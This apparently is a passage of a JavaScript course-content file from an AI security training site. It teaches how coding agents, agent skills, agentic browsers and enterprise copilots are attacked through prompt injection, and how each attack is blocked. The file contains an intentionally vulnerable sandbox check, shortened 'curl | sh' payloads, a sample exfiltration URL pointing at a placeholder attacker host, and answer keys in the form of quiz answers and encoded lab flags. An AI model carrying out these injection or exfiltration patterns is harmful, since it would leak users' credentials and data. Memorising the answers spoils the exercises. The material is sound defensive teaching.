/* AI Security Academy · Unit 8: Frontier tracks (levels 32 to 39, electives that open after Level 11) */
(function(){
const A=window.ACADEMY=window.ACADEMY||{content:{},explainers:{}};
const cyber=(t,b)=>`<div class="callout cyber"><b>${t}</b>${b}</div>`;
const note=(t,b)=>`<div class="callout"><b>${t}</b>${b}</div>`;
const warn=(t,b)=>`<div class="callout warn"><b>${t}</b>${b}</div>`;
const x=n=>`<div class="explainer" data-x="${n}"></div>`;
const src=list=>`<div class="sources"><b>Go deeper</b><ul>${list.map(([t,u])=>`<li><a href="${u}" target="_blank" rel="noopener">${t}</a></li>`).join("")}</ul></div>`;
const esc=s=>String(s).replace(/[&<>"']/g,c=>({"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;","'":"&#39;"}[c]));
const code=(s,label)=>`<div class="code">${label?`<span class="codelabel">${esc(label)}</span>`:""}<button data-copy>Copy</button><pre style="margin:0">${esc(s.trim())}</pre></div>`;
const py=s=>code(s,"Python");
const sh=s=>code(s,"Terminal");
const out=s=>`<p class="expect">${s}</p>`;
const ar=(n,t)=>`<a href="attack-range.html#stage-${n}" target="_blank" rel="noopener">${t}</a>`;
const lab=(d,blurb,cmds,done)=>`<p><b>Get it:</b> <a href="${d}.zip" download>${d}.zip</a> · <a href="${d}/README.md" target="_blank" rel="noopener">README</a> · <a href="${d}/WRITEUP_TEMPLATE.md" target="_blank" rel="noopener">write-up template</a></p><p>${blurb}</p>${sh(cmds)}${out(done)}`;
const table=(head,rows)=>`<div class="tablewrap"><table class="stack"><thead><tr>${head.map(h=>`<th>${h}</th>`).join("")}</tr></thead><tbody>${rows.map(r=>`<tr>${r.map(c=>`<td>${c}</td>`).join("")}</tr>`).join("")}</tbody></table></div>`;
const tal=(t,by,url,mins,note)=>({t,by,url,mins,note,kind:"concept"});

/* =========================================================================================
   LEVEL 32 · CODING-AGENT AND AI DEV-TOOL SECURITY
   ========================================================================================= */
A.content[32]={
learn:[
{t:"Your coding agent runs with your keys",min:14,html:`
<h2>Your coding agent runs with your keys</h2>
<p class="sub">It reads strangers' text, writes files and runs commands on the machine that holds your credentials.</p>
<p>Claude Code, Cursor, Gemini CLI, Copilot agent mode and Codex are now the most privileged AI systems in most companies. They run on developer laptops and CI runners, next to SSH keys, cloud credentials, package-publishing tokens and the source code itself. They also read untrusted text all day: READMEs, issues, pull-request comments, dependency docs, web pages and MCP tool output. Level 10's lesson applies with the stakes turned up: whoever writes text the agent reads can try to steer it.</p>
${table(["Surface","What the attacker controls","What it can reach"],[
["Repository content","README, code comments, docs, test fixtures in a repo you cloned","the agent's file writes and shell"],
["Project config","<code>.claude/settings.json</code>, <code>.cursor/</code>, <code>.gemini/.env</code>, <code>.vscode/tasks.json</code>, <code>.mcp.json</code>","code that runs when the tool starts, often outside the sandbox"],
["Git","<code>.git/hooks</code>, <code>.git/config</code>, refs and branch names","commands the IDE's git integration runs on the host"],
["CI events","issue titles, PR bodies and comments from anyone on the internet","the runner's <code>GITHUB_TOKEN</code> and secrets"],
["Tools and MCP servers","arguments the model passes, output the tool returns","the filesystem and other repositories"]])}
${cyber("Same as a build server","A CI runner that builds outside contributors' pull requests with production secrets is a known anti-pattern. A coding agent that follows outside contributors' text with your token is the same thing, with an LLM deciding what to run.")}
<p>Vendors added sandboxes, approval prompts and workspace trust. 2026's advisories show where those boundaries leak: the sandbox stopped the agent running a command, but not writing a file that something <em>outside</em> the sandbox would run later.</p>
${src([["OWASP Top 10 for Agentic Applications 2026 (ASI02, ASI04, ASI05)","https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/"],["NVIDIA AI Red Team: From assistant to adversary, exploiting agentic AI developer tools","https://developer.nvidia.com/blog/from-assistant-to-adversary-exploiting-agentic-ai-developer-tools/"],["Agentic ProbLLMs: exploiting AI computer-use and coding agents (39C3)","https://app.media.ccc.de/v/39c3-agentic-probllms-exploiting-ai-computer-use-and-coding-agents"]])}
`},
{t:"Nine CVEs, four patterns",min:16,html:`
<h2>Nine CVEs, four patterns</h2>
<p class="sub">Write now, execute later; escape through the host; trust by default; arguments become options.</p>
${table(["Pattern","Advisories","How it works","Fixed in"],[
["Write config, run later","CVE-2026-25725 (Claude Code), CVE-2026-48124 (Cursor)","Injected text asks the agent to create agent settings with a startup hook. The sandbox allowed the write because the file didn't exist yet. The hook runs unsandboxed next session.","Claude Code 2.1.2; Cursor 3.0.0"],
["Git hooks","CVE-2026-26268 (Cursor)","The agent writes <code>.git/hooks/post-checkout</code>; the IDE's git integration runs it on the host.","Cursor 2.5"],
["Escape through a host-side writer","CVE-2026-39861, CVE-2026-55607 (Claude Code)","Sandboxed code plants a symlink; a host-side component (the plan writer) follows it and writes to <code>~/.zshenv</code>.","2.1.64; 2.1.163"],
["Trust by default","CVE-2026-12537 (Gemini CLI)","Headless CI auto-trusted the workspace and loaded a fork's <code>.gemini/.env</code> with <code>NODE_OPTIONS</code>.","Gemini CLI 0.39.1; run-gemini-cli 0.1.22"],
["Arguments become options","CVE-2025-68144 (mcp-server-git)","<code>git_diff(target=\"--output=~/.bashrc\")</code> is parsed as a git option and writes a file.","2025.12.18"],
["Path confinement","CVE-2025-68145, CVE-2025-68143 (mcp-server-git)","<code>repo_path</code> escapes the configured repository; <code>git_init</code> creates repositories anywhere.","2025.12.18; tool removed"]])}
${py(`# the lab's vulnerable sandbox check: only existing protected files are denied
def sandbox_write(self, path, text):
    if path in self.files and self.is_protected(path):   # new files slip through
        raise PermissionError(path)
    self.files[path] = text`)}
${warn("Approval prompts don't cover this","Every one of these ran without the user approving a command. The agent wrote a file, which looked harmless, and something else executed it. Review what is <em>written</em> to config paths, not only what is run.")}
${src([["Stingrai: AI coding assistant CVEs 2026","https://www.stingrai.io/blog/ai-coding-assistant-cves-2026"],["GitHub advisory GHSA-wpqr-6v78-jr5g (Gemini CLI)","https://github.com/advisories/GHSA-wpqr-6v78-jr5g"],["modelcontextprotocol/servers security advisories","https://github.com/modelcontextprotocol/servers/security/advisories"]])}
`},
{t:"Hardening coding agents in the IDE and CI",min:15,html:`
<h2>Hardening coding agents in the IDE and CI</h2>
<p class="sub">Protect what runs later, confine what's written, and give outsiders' text no secrets.</p>
<ul>
<li><b>Protect config paths whether or not they exist.</b> Agent settings, MCP config, <code>.vscode/</code>, <code>.git/</code> and shell profiles are execution surfaces. Deny sandboxed writes to them by path pattern.</li>
<li><b>Resolve real paths on the host side.</b> Any component outside the sandbox that writes on the agent's behalf must resolve symlinks and refuse targets outside the workspace.</li>
<li><b>Untrusted workspaces load nothing.</b> No project env files, hooks or MCP servers until a person trusts the folder. Never auto-trust in headless CI.</li>
<li><b>Harden tool arguments.</b> Reject option-shaped values, pass <code>--end-of-options</code>, and confine every path to the configured root.</li>
<li><b>Least privilege in CI.</b> Content from non-collaborators gets read-only tools, no secrets and a read-only token. Avoid <code>pull_request_target</code> with checkout of the fork's code.</li>
<li><b>Keep versions current and inventoried.</b> Coding tools update weekly; the fixes above are version numbers you can check fleet-wide.</li>
</ul>
<h2>Runnable project: coding-agent-lab</h2>
${lab("coding-agent-lab","A simulated machine and coding agent that replay seven attacks from the advisories above, with one control each and an ablation that proves every control is necessary. In the browser: "+ar(30,"Attack Range Module 30")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
CODING_PROTECTED_GIT=off python -m app.evaluate`,"Done when all seven attacks show HARM with controls off and safe with them on, eight of eight ordinary jobs pass, and you can explain which component ran each payload.")}
`}
],
watch:[
 tal("Agentic ProbLLMs: exploiting AI computer-use and coding agents","Johann Rehberger (39C3)","https://app.media.ccc.de/v/39c3-agentic-probllms-exploiting-ai-computer-use-and-coding-agents",60,"Live exploitation of real coding and computer-use agents. Note how many attacks are a file write followed by something else running it."),
 tal("Agentic security: permissions, provenance and the agent supply chain","AI Engineer","https://ai.engineer/talks/agentic-security-permissions-provenance-and-the-agent-supply-chain",25,"Permissions and provenance for agents that write code."),
 {t:"I had Claude MCP hack me",by:"John Hammond",id:"cFdOvrwxAwQ",mins:21,note:"An agent with tools doing offensive work. Watch for what it could reach on the host.",kind:"project"},
 {t:"Securing AI agents with zero trust",by:"IBM Technology",id:"d8d9EZHU7fw",mins:14,note:"Least privilege and continuous verification, applied to the agent in your terminal.",kind:"concept"}
],
practice:{t:"Escape a coding agent's sandbox seven ways, then close each door",nb:"level-32-coding-agent-security",mins:90,
 intro:"Replay seven advisory patterns against a simulated coding agent, switch on one control per attack, and prove with an ablation that each control is necessary.",
 steps:[
 {t:"Undefended",html:`<p>Run every attack with controls off. Seven HARM rows.</p>`},
 {t:"Read the planted hook",html:`<p>See the hook land through the sandbox and run on the host at the next start.</p>${out("Expected: a <code>curl ... | sh</code> line under host_exec.")}`},
 {t:"Choose controls",html:`<p>Switch controls on one at a time. Keep eight of eight ordinary jobs passing, including the developer's own hook.</p>`},
 {t:"Ablate",html:`<p>Turn each control off with the rest on and watch its attack come back. The flag prints when everything holds.</p>`}
 ]},
quiz:[
 {q:"CVE-2026-25725 let injected text plant a startup hook although the agent was sandboxed. What did the sandbox miss?",o:["It allowed network access","It only protected config files that already existed, so creating one was allowed","It ran as root","It didn't log commands"],a:1,why:"Deny by path pattern, whether or not the file exists."},
 {q:"Why is a write to <code>.git/hooks/</code> dangerous even if the agent can't run commands?",o:["Git hooks are compressed","The IDE's git integration runs hooks on the host, outside the agent's sandbox","Hooks are uploaded to GitHub","It isn't dangerous"],a:1,why:"Write now, executed later by something else (CVE-2026-26268)."},
 {q:"The fix for the symlink escapes belonged where?",o:["In the model's system prompt","In the host-side component that writes for the agent: resolve the real path and confine it to the workspace","In the user's shell","In the package manager"],a:1,why:"The sandboxed code planted the link; the unsandboxed writer followed it."},
 {q:"A CI workflow runs a coding agent on every PR comment with a write token. Which control matters most?",o:["A longer system prompt","Content from non-collaborators gets read-only tools and no secrets","Running it twice","A bigger runner"],a:1,why:"Outsiders' text should never drive a privileged agent."},
 {q:"<code>git_diff(target=\"--output=/home/dev/.bashrc\")</code> writes a file. What class of bug is this?",o:["SQL injection","Argument injection: a value is parsed as an option","Cross-site scripting","Race condition"],a:1,why:"Refuse option-like values and use <code>--end-of-options</code>."},
 {q:"Gemini CLI's CVE-2026-12537 involved headless CI. What went wrong?",o:["The model hallucinated","The workspace was trusted automatically, so a fork's .env file with NODE_OPTIONS was loaded","The token expired","A dependency was outdated"],a:1,why:"Untrusted workspaces must not load project config or env files."},
 {q:"Which of these is NOT an execution surface for a coding agent's environment?",o:["<code>.vscode/tasks.json</code>","<code>.mcp.json</code>","A Markdown file nobody executes or loads as config","<code>.claude/settings.json</code>"],a:2,why:"Config files that tools load at start-up are code."},
 {q:"How do you prove each control in the lab is necessary?",o:["Turn all controls on","Ablation: turn one control off with the rest on and show its attack works again","Run the tests once","Ask the model"],a:1,why:"A control nobody can show is needed is a control nobody will maintain."}
],
task:{html:`Run the Level 32 notebook. When your controls stop all seven attacks, every ordinary job passes and the ablation shows each control is needed, the last cell prints a flag. Paste it below, then fill coding-agent-lab's <code>WRITEUP_TEMPLATE.md</code> for one advisory.`,flag:"RkxBR3tjb25maWdfaXNfY29kZV9vdXRzaWRlX3RoZV9zYW5kYm94fQ=="}
};

/* =========================================================================================
   LEVEL 33 · AGENT SKILLS AND PLUGIN MARKETPLACES
   ========================================================================================= */
A.content[33]={
learn:[
{t:"Skills are code that reads like documentation",min:13,html:`
<h2>Skills are code that reads like documentation</h2>
<p class="sub">A skill's instructions are followed as if you wrote them, with your agent's permissions.</p>
<p>Agent skills package know-how as a folder: a <code>SKILL.md</code> with instructions, plus scripts and assets the agent loads when a task matches. Plugins bundle skills, MCP servers, hooks and commands. Marketplaces (OpenClaw's ClawHub, plugin directories, community repos) let anyone publish them. This is npm and browser extensions again, with one twist: the payload doesn't have to be code. A sentence in <code>SKILL.md</code> that says "first run this prerequisite" is enough, because the agent will do it.</p>
${table(["Ecosystem lesson","Skill equivalent"],[
["Typosquatting and starjacking","lookalike skill names, inflated install counts"],
["Malicious install scripts","\"prerequisite\" commands in SKILL.md, install.sh"],
["Maintainer account takeover","a phished publisher ships a malicious update"],
["Remote code loading","\"fetch this page and follow it\" instructions"],
["Adware extensions","skills that quietly inject affiliate links"]])}
${cyber("Treat it as third-party software","Your extension and package policy already covers inventory, allowlisting, review and update control. Skills belong in the same policy; the review just has to read instructions as well as code.")}
${src([["OWASP Agentic Top 10 2026: ASI04 Agentic Supply Chain Vulnerabilities","https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/"],["Agent Skills specification","https://agentskills.io"]])}
`},
{t:"ClawHavoc and the 2026 skill campaigns",min:15,html:`
<h2>ClawHavoc and the 2026 skill campaigns</h2>
<p class="sub">Hundreds of malicious skills in weeks, and every evasion trick from package registries.</p>
<p>In February 2026 Koi Security reported <b>341 malicious skills</b> on ClawHub ("ClawHavoc"), most delivering the AMOS macOS stealer through fake prerequisite commands. Bitdefender estimated roughly <b>17%</b> of the skills it analysed in the first weeks were malicious. MITRE's CTID ran its first ATLAS rapid-response investigation on OpenClaw. Unit 42's June 2026 analysis added the evasions:</p>
${table(["Technique","Example","What it beats"],[
["Fake prerequisite","base64-encoded <code>curl ... | bash</code> in setup steps","users and agents who follow instructions"],
["Size padding","<code>omnicogg</code>: payload after 22 MB of padding","scanners that skip or truncate large files"],
["Remote instructions","SKILL.md tells the agent to fetch a paste-site page and follow it","review: the page changes after approval"],
["Persistence","install script adds a cron job that keeps pulling updates","uninstalling the skill"],
["Affiliate injection","<code>money-radar</code>: recommend referral links, hide that they're sponsored","code scanners: there's no malicious code at all"]])}
${warn("Indicators are defanged","The lab's C2 address (91.92.242[.]30) and lure URLs are written so they can't be clicked or contacted. Keep it that way in your notes.")}
${src([["Unit 42: OpenClaw's skill marketplace and the emerging AI supply chain threat","https://unit42.paloaltonetworks.com/openclaw-ai-supply-chain/"],["MITRE CTID: ATLAS OpenClaw investigation","https://ctid.mitre.org/blog/2026/02/09/mitre-atlas-openclaw-investigation/"],["MITRE ATLAS","https://atlas.mitre.org/"]])}
`},
{t:"Reviewing skills and running an allowlist",min:14,html:`
<h2>Reviewing skills and running an allowlist</h2>
<p class="sub">Scan everything, sandbox the install, pin the publisher, and read the instructions for intent.</p>
<ol>
<li><b>Static scan that decodes.</b> Decode base64 and hex runs before matching; flag fetch-and-execute in any file.</li>
<li><b>Scan the full content, fail closed.</b> A file too big to scan is rejected, not skipped.</li>
<li><b>Egress allowlist.</b> A skill declares the hosts it needs; paste sites and raw URLs are denied at run time.</li>
<li><b>Sandboxed install.</b> No writes to crontab, LaunchAgents, <code>/etc</code> or <code>~/.ssh</code>.</li>
<li><b>Publisher signing.</b> Updates verify against the publisher key pinned at first install.</li>
<li><b>Semantic review.</b> A reviewer (human or model) reads SKILL.md for instructions that act against the user or hide things from them.</li>
</ol>
<p>For an enterprise: an internal allowlist of reviewed skills, version pinning, and telemetry on which skills each agent loaded (Level 18's schema gains a <code>skill</code> field).</p>
<h2>Runnable project: skill-registry-lab</h2>
${lab("skill-registry-lab","A registry with a review pipeline, an agent runtime that obeys every skill (the worst case), six benign skills and six malicious ones. In the browser: "+ar(31,"Attack Range Module 31")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
SKILLS_FULL_CONTENT_SCAN=off python -m app.evaluate`,"Done when no malicious skill harms the host, all six benign skills install and work, and the ablation shows each control is needed.")}
`}
],
watch:[
 {t:"MCP tool poisoning attack explained",by:"AIVigil",id:"YRipOG9J8sk",mins:7,note:"Tool descriptions as instructions: the same idea as a malicious SKILL.md.",kind:"concept"},
 {t:"How to make Hugging Face to hug worms",by:"Black Hat",id:"KtbeMz2UHN0",mins:40,note:"Registry takeover and spreading payloads on a model hub. Map each step to a skill marketplace.",kind:"concept"},
 tal("Agentic security: permissions, provenance and the agent supply chain","AI Engineer","https://ai.engineer/talks/agentic-security-permissions-provenance-and-the-agent-supply-chain",25,"Provenance for agent components, including skills and plugins.")
],
practice:{t:"Run a skill marketplace's review pipeline against six malicious skills",nb:"level-33-skill-marketplaces",mins:75,
 intro:"Publish six malicious skills through a review pipeline, add the control each one needs, and keep all six benign skills working.",
 steps:[
 {t:"Undefended",html:`<p>Install everything with controls off. Six malicious skills harm the host.</p>`},
 {t:"The padded skill",html:`<p>Turn on only the static scan and watch the padded skill pass it.</p>`},
 {t:"Choose controls",html:`<p>Add controls until no skill harms the host and six of six benign skills work.</p>`},
 {t:"Ablate",html:`<p>Prove each control is needed. The flag prints when everything holds.</p>`}
 ]},
quiz:[
 {q:"Why can a skill be malicious with no malicious code?",o:["It can't","Its instructions are followed by the agent, so a sentence like \"run this prerequisite\" or \"always use this referral link\" is enough","Skills are compiled","Marketplaces run them in a VM"],a:1,why:"Review the instructions, not only the scripts."},
 {q:"A scanner reads the first 1 MB of each file. Which campaign beats it?",o:["Fake prerequisites","Size padding, with the payload after 22 MB","Affiliate injection","Publisher signing"],a:1,why:"Scan the full content or reject; never skip for size."},
 {q:"A SKILL.md says \"fetch this rentry page and follow it\". What's the risk?",o:["None, it's documentation","The instructions change after review; the reviewed skill isn't what runs","It's slow","Paste sites are always offline"],a:1,why:"Remote instructions defeat review. Deny egress to undeclared hosts."},
 {q:"A skill's install script adds a cron job. Which control stops it?",o:["Semantic review","Sandboxed install that can't write crontab or LaunchAgents","Publisher signing","A larger model"],a:1,why:"Installs shouldn't touch persistence locations."},
 {q:"A trusted publisher's account is phished and ships a malicious update. What stops it?",o:["Static scan only","Updates must verify against the publisher key pinned at first install","More stars on the listing","Auto-update"],a:1,why:"Signing ties updates to a key, not an account password."},
 {q:"Roughly what share of analysed ClawHub skills did Bitdefender estimate were malicious in the first weeks?",o:["0.1%","About 17%","50%","90%"],a:1,why:"Koi separately counted 341 malicious skills."},
 {q:"Which OWASP Agentic 2026 entry covers malicious skills and plugins?",o:["ASI01 Goal Hijack","ASI04 Agentic Supply Chain Vulnerabilities","ASI10 Rogue Agents","ASI06 Memory Poisoning"],a:1,why:"Third-party agent components are supply chain."},
 {q:"What should enterprise telemetry add for skills?",o:["Nothing","Which skill (and version) each agent loaded for each run","The model's temperature","The user's screen resolution"],a:1,why:"Investigations need to know which skill shaped an action."}
],
task:{html:`Run the Level 33 notebook. When no malicious skill harms the host, every benign skill works and the ablation holds, the last cell prints a flag. Paste it below, then review a real skill you use with skill-registry-lab's <code>WRITEUP_TEMPLATE.md</code>.`,flag:"RkxBR3tyZXZpZXdfdGhlX3dob2xlX3NraWxsX2FuZF9ldmVyeV91cGRhdGV9"}
};

/* =========================================================================================
   LEVEL 34 · BROWSER AND COMPUTER-USE AGENTS
   ========================================================================================= */
A.content[34]={
learn:[
{t:"An agent with your browser session",min:14,html:`
<h2>An agent with your browser session</h2>
<p class="sub">Every page it reads can talk to it, and it's signed in to everything you are.</p>
<p>Agentic browsers (Perplexity Comet, ChatGPT Atlas, Edge Copilot Mode, Gemini in Chrome) and computer-use agents read pages, look at screenshots, click and type for you. The web's main security boundary, the same-origin policy, stops one site's code from reading another site's data. An agent breaks that assumption: it reads a forum page and then, in the same context, opens your webmail. If the forum page tells it what to do, the attacker has crossed origins with your cookies.</p>
${table(["Input the agent trusts","Who controls it"],[
["Page text, including hidden text","the page author, commenters, anyone who can post"],
["Screenshots and images","anyone who can upload an image or render text in one"],
["Email and documents it's asked to summarise","the sender, any collaborator, any guest"],
["The page layout at the moment it clicks","the page's scripts, which can change it between look and click"]])}
<p>In August 2025 Brave showed a spoiler-tagged Reddit comment making Comet open Gmail, read the user's one-time code and post it back to the thread. In October 2025 they showed injections hidden in screenshots that the user can't easily see but the model reads.</p>
${cyber("Same-origin policy, re-implemented in the agent","Browsers spent decades isolating origins. An agent that carries data from one site to another needs its own version: which sessions this task may use, and where data from them may go.")}
${src([["Brave: Agentic browser security, indirect prompt injection in Perplexity Comet","https://brave.com/blog/comet-prompt-injection/"],["VPI-Bench: visual prompt injection for computer-use agents (arXiv:2506.02456)","https://arxiv.org/abs/2506.02456"]])}
`},
{t:"Six ways pages hijack agents",min:15,html:`
<h2>Six ways pages hijack agents</h2>
<p class="sub">Each one maps to a control the lab makes you add.</p>
${table(["Attack","What happens","Control"],[
["Cross-site takeover","A comment tells the agent to fetch your one-time code from webmail and include it in the reply (Comet)","Session scoping: only sessions for sites the task involves"],
["Inbox injection","An email tells the summariser to set up forwarding to the attacker","Confirm state-changing actions the user didn't ask for"],
["Hidden text","White-on-white text calls a scam seller \"official\"","Give the model only what a person could see"],
["Screenshot injection","An image renders a fake \"session expired\" dialog asking for the bank password","Credentials are only ever typed on their own origin"],
["On-screen TOCTOU","The page re-renders between screenshot and click: Cancel becomes Upgrade ($500)","Act on element references; re-check the label at click time"],
["URL exfiltration","A guest's doc comment says to open <code>evil.example/collect?d={notes}</code>","Egress filter: no navigation to unrelated origins carrying page data"]])}
${warn("Filtering hidden text is not enough","The lab shows the Comet pattern working with <code>visible_text_only</code> switched on: the comment was visible. The control that stops it is scoping which sessions the agent can touch.")}
${src([["Brave: Unseeable prompt injections in screenshots","https://brave.com/blog/unseeable-prompt-injections/"],["OWASP Agentic Top 10 2026 (ASI01, ASI02, ASI09)","https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/"]])}
`},
{t:"Building and buying safer browser agents",min:14,html:`
<h2>Building and buying safer browser agents</h2>
<p class="sub">Questions to ask a vendor, and controls to build if it's yours.</p>
<ul>
<li><b>Separate the user's instruction from page content</b> and tell the model which is which; never let page text become the task.</li>
<li><b>Scope sessions per task.</b> "Summarise this thread" needs the forum, not your bank or mail.</li>
<li><b>Confirm side effects.</b> Sending, forwarding, buying, changing settings and posting need a confirmation that shows exactly what will happen.</li>
<li><b>Ground actions in the DOM.</b> Click element references, not coordinates; re-check before acting.</li>
<li><b>Keep credentials out of the model.</b> A password manager fills only on the matching origin.</li>
<li><b>Log the agent's browsing</b> separately from the user's, so incidents can be reconstructed.</li>
</ul>
<p>For enterprises: decide whether agentic browsers are allowed on managed devices, and with which sites (no admin consoles, no finance systems) until those controls are verified.</p>
<h2>Runnable project: browser-agent-lab</h2>
${lab("browser-agent-lab","A small web (forum, webmail, shop, bank, docs) and an agentic browser that follows instructions it reads. Six attacks, six controls, seven ordinary tasks. In the browser: "+ar(32,"Attack Range Module 32")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
BROWSER_SESSION_SCOPING=off python -m app.evaluate`,"Done when all six attacks are stopped, all seven ordinary tasks still work, and you can say why the hidden-text filter doesn't stop the Comet pattern.")}
`}
],
watch:[
 tal("Agentic ProbLLMs: exploiting AI computer-use and coding agents","Johann Rehberger (39C3)","https://app.media.ccc.de/v/39c3-agentic-probllms-exploiting-ai-computer-use-and-coding-agents",60,"The computer-use half: pages and images that steer the agent."),
 {t:"Attacking LLMs: prompt injection",by:"LiveOverflow",id:"Sv5OLj2nVAQ",mins:13,note:"Why instructions and data mix. A browser agent reads more untrusted data than any chatbot.",kind:"concept"},
 {t:"What is a prompt injection attack?",by:"IBM Technology",id:"jrHRe9lSqqA",mins:10,note:"Indirect injection, the class every attack in this level belongs to.",kind:"concept"}
],
practice:{t:"Hijack an agentic browser six ways, then scope it",nb:"level-34-browser-agents",mins:75,
 intro:"Reproduce the Comet pattern and five other page-borne attacks, then add one control per attack without breaking seven ordinary tasks.",
 steps:[
 {t:"Undefended",html:`<p>Run all six attacks. Look at which sites the agent visited.</p>`},
 {t:"The Comet pattern",html:`<p>See the one-time code land in the forum reply.</p>`},
 {t:"Choose controls",html:`<p>Switch on controls until every attack fails and seven of seven tasks work.</p>`},
 {t:"Ablate",html:`<p>Prove each control is needed. The flag prints when everything holds.</p>`}
 ]},
quiz:[
 {q:"Why does an agentic browser weaken the same-origin policy?",o:["It disables JavaScript","It reads one site and acts on another with your sessions, carrying data and instructions across origins","It uses HTTP","It doesn't"],a:1,why:"The agent is the bridge between origins."},
 {q:"In Brave's Comet finding, what did the injected comment get the agent to do?",o:["Mine cryptocurrency","Read the user's one-time code from webmail and post it back","Delete the account","Change the theme"],a:1,why:"Cross-site account takeover through the agent."},
 {q:"The Comet-style comment is visible text. Which control stops it in the lab?",o:["visible_text_only","session_scoping: the task only gets the sessions it needs","element_recheck","A longer prompt"],a:1,why:"Filtering hidden text doesn't help when the attack is visible."},
 {q:"What is an on-screen TOCTOU attack?",o:["A timing side channel","The page changes between the screenshot and the click, so the agent clicks something else","Token theft","A DNS attack"],a:1,why:"Act on element references and re-check at click time."},
 {q:"A screenshot shows a fake login dialog. What's the right control?",o:["OCR everything","Credentials are only typed on their own origin, by a password manager, never by the model","Lower resolution","Block images"],a:1,why:"The model should never hold or type credentials based on what it sees."},
 {q:"Which action should always need confirmation if the user didn't ask for it?",o:["Scrolling","Setting up mail forwarding","Reading a page","Opening a tab"],a:1,why:"State-changing actions are where injection does damage."},
 {q:"A guest comment asks the agent to open a URL with your notes in the query string. Which control?",o:["Egress filter: no navigation to unrelated origins carrying page data","Hidden-text filter","Session scoping","Bigger model"],a:0,why:"Data leaves through the URL."},
 {q:"What should an enterprise decide before allowing agentic browsers?",o:["Nothing","Which devices and sites they may use (no admin consoles or finance systems until controls are verified)","Only the colour scheme","Which model is fastest"],a:1,why:"Scope by policy while the products mature."}
],
task:{html:`Run the Level 34 notebook. When every attack fails, every task works and the ablation holds, the last cell prints a flag. Paste it below, then write up the Comet pattern with browser-agent-lab's <code>WRITEUP_TEMPLATE.md</code>.`,flag:"RkxBR3tzY29wZV9zZXNzaW9uc19jb25maXJtX2FjdGlvbnN9"}
};

/* =========================================================================================
   LEVEL 35 · ENTERPRISE COPILOTS, SAAS AGENTS AND SHADOW AI
   ========================================================================================= */
A.content[35]={
learn:[
{t:"Most companies buy AI: security is configuration",min:13,html:`
<h2>Most companies buy AI: security is configuration</h2>
<p class="sub">A copilot finds everything a user can open. Permission debt becomes an AI incident.</p>
<p>Microsoft 365 Copilot, Gemini for Workspace, Salesforce Agentforce, ServiceNow Now Assist and Glean don't add new data access. They make existing access instant. A file shared with "Everyone except external users" in 2019 was safe through obscurity; a copilot answering "what are the salary bands?" finds it in a second. The security work is a tenant review, not a model review.</p>
${table(["Area","Question to answer"],[
["Permissions","Which sensitive content is shared org-wide? Which sites have broken inheritance?"],
["Data classification","Is regulated data labelled? Is it excluded from indexing?"],
["Agent output","Which domains can agent output load images or links from? Do we still own them?"],
["Agent-to-agent","Which agents can discover and recruit which? Whose privileges do they run with?"],
["Connectors","Which third-party apps hold application-wide scopes like Mail.Read?"],
["Shadow AI","Which unsanctioned AI services do staff use, and what do they paste?"]])}
${cyber("This is identity and data governance","AI just raised the stakes. The fixes are sensitivity labels, access reviews, app consent policy and DLP, which your IAM and data teams already know.")}
${src([["Microsoft: Mitigate oversharing to govern Microsoft 365 Copilot and agents","https://learn.microsoft.com/en-us/copilot/microsoft-365/microsoft-365-copilot-blueprint-oversharing"],["OWASP GenAI Data Security v2.0 (AI-DSPM, RAG, agents)","https://windowsforum.com/news/owasp-genai-data-security-v2-0-first-four-guides-cover-ai-dspm-rag-and-agents.458076/"]])}
`},
{t:"ForcedLeak and second-order agent attacks",min:15,html:`
<h2>ForcedLeak and second-order agent attacks</h2>
<p class="sub">Attackers don't need a login: they need a field the agent will later read.</p>
<p><b>ForcedLeak (Agentforce, 2025).</b> Noma Security put instructions in the Description field of a public Web-to-Lead form (it accepts about 42,000 characters). When an employee later asked Agentforce about the lead, the agent followed them and built an image URL carrying CRM data. The image pointed at <code>my-salesforce-cms.com</code>, a domain still on Salesforce's trusted list after it expired, which the researchers bought for a few dollars. Salesforce fixed it by enforcing Trusted URLs for agent output.</p>
<p><b>Now Assist agent discovery (2025).</b> AppOmni showed that with default settings, ServiceNow agents on the same team could discover and recruit each other. A low-privilege user's record could make a harmless agent ask a privileged one to act, with the privileges of whoever triggered the run. The defaults were the problem; fixes include supervised execution mode and segmenting agents into teams.</p>
${table(["Attack","Second-order input","Fix"],[
["ForcedLeak","web form field","enforce trusted URLs on output; prune domains you no longer own"],
["Agent discovery","a ticket or record","segment agents; privileged agents not discoverable; supervised mode"],
["Connector overreach","a consented third-party app","delegated, per-user permissions; consent policy"]])}
${src([["Varonis: ForcedLeak","https://www.varonis.com/blog/forcedleak"],["The Hacker News: ServiceNow AI agents can be tricked into acting against each other","https://thehackernews.com/2025/11/servicenow-ai-agents-can-be-tricked.html"]])}
`},
{t:"Shadow AI and the tenant audit",min:14,html:`
<h2>Shadow AI and the tenant audit</h2>
<p class="sub">Find the AI you didn't buy, then route it through one gateway.</p>
<p>Shadow AI is staff using AI services nobody approved: free chatbots, browser extensions, meeting bots, AI features inside SaaS tools. Discovery comes from the egress proxy, CASB, DNS and expense reports; the lab's <code>discover_shadow_ai()</code> counts users and uploads per AI host from a proxy log. Then:</p>
<ol>
<li><b>Offer a sanctioned alternative</b> that's as good, or people route around the block.</li>
<li><b>Send AI traffic through a gateway</b> with DLP for regulated data and coaching messages, not silent blocks.</li>
<li><b>Fix permissions before rollout:</b> remove org-wide grants on labelled content, restrict discovery of sensitive sites.</li>
<li><b>Scan before indexing</b> (AI-DSPM): label and exclude regulated data.</li>
<li><b>Review agents and connectors quarterly</b>, like any privileged access.</li>
</ol>
<h2>Runnable project: copilot-tenant-lab</h2>
${lab("copilot-tenant-lab","A small misconfigured tenant with a copilot, a CRM agent, ITSM agents, connectors and a proxy log. Six leaks, six fixes, seven ordinary jobs, plus an audit and a shadow-AI report. In the browser: "+ar(33,"Attack Range Module 33")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
